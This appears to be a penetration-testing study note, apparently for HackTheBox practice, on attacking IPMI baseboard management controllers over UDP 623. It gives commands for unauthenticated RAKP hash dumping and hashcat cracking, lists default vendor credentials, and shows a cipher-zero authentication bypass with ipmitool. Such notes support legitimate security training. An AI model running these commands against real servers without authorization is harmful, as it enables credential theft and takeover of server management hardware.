---
tags: [service]
---
# 623 - IPMI (UDP)

> The baseboard management controller (BMC) protocol on server hardware. A protocol flaw lets you **dump
> password hashes remotely, unauthenticated** — then crack them offline.
> Related: [[Service Enumeration Methodology]] · [[Password Attacks MOC]] · [[Hash Cracking]] · [[Nmap Deep Dive]]

## What it is
IPMI is how out-of-band management controllers (iDRAC/iLO/Supermicro BMC, etc.) are administered — over **UDP
623**. BMCs run their own always-on mini-OS beside the host, so compromising one is powerful. The headline issue
is a design flaw in **IPMI 2.0 RAKP** authentication that leaks password hashes to *anyone who asks*.

## First moves (UDP — easy to miss)
```bash
sudo nmap -sU -p623 --script "ipmi-version,ipmi-cipher-zero" $IP
```

## Dump hashes — CVE-2013-4786 (RAKP, unauthenticated)
During IPMI 2.0 auth the BMC returns a salted **HMAC** hash of the user's password *before* authentication
completes — grab it and crack offline. Metasploit automates it:
```bash
# msf: auxiliary/scanner/ipmi/ipmi_dumphashes   (set RHOSTS)
#   → outputs "<user>:<hash>" lines (RAKP HMAC-SHA1)
hashcat -m 7300 ipmi_hashes.txt /usr/share/wordlists/rockyou.txt      # 7300 = IPMI2 RAKP HMAC-SHA1
```
Default BMC accounts are common targets: `ADMIN/ADMIN` (Supermicro), `root/calvin` (Dell iDRAC), `admin/admin`.
→ [[Password Attacks MOC]] · [[Hash Cracking]]

## Cipher Zero auth bypass
Some BMCs accept **cipher suite 0**, which disables auth entirely — log in with any password:
```bash
# msf: auxiliary/scanner/ipmi/ipmi_cipher_zero
ipmitool -I lanplus -C 0 -H $IP -U ADMIN -P anything user list       # cipher 0 = no real auth
```
From a BMC you can often reset host passwords, mount virtual media, or power-cycle into single-user mode.

## Pitfalls
- **UDP** — invisible to TCP scans; only found if you scan UDP. → [[Nmap Deep Dive]]
- The RAKP hash dump is the *unauthenticated* win — don't wait for creds to try it.
- Wrong hashcat mode — IPMI2 RAKP is **7300**, not a generic HMAC mode.
- Rare on standard HTB Linux boxes; expect it on hardware/enterprise-themed targets.
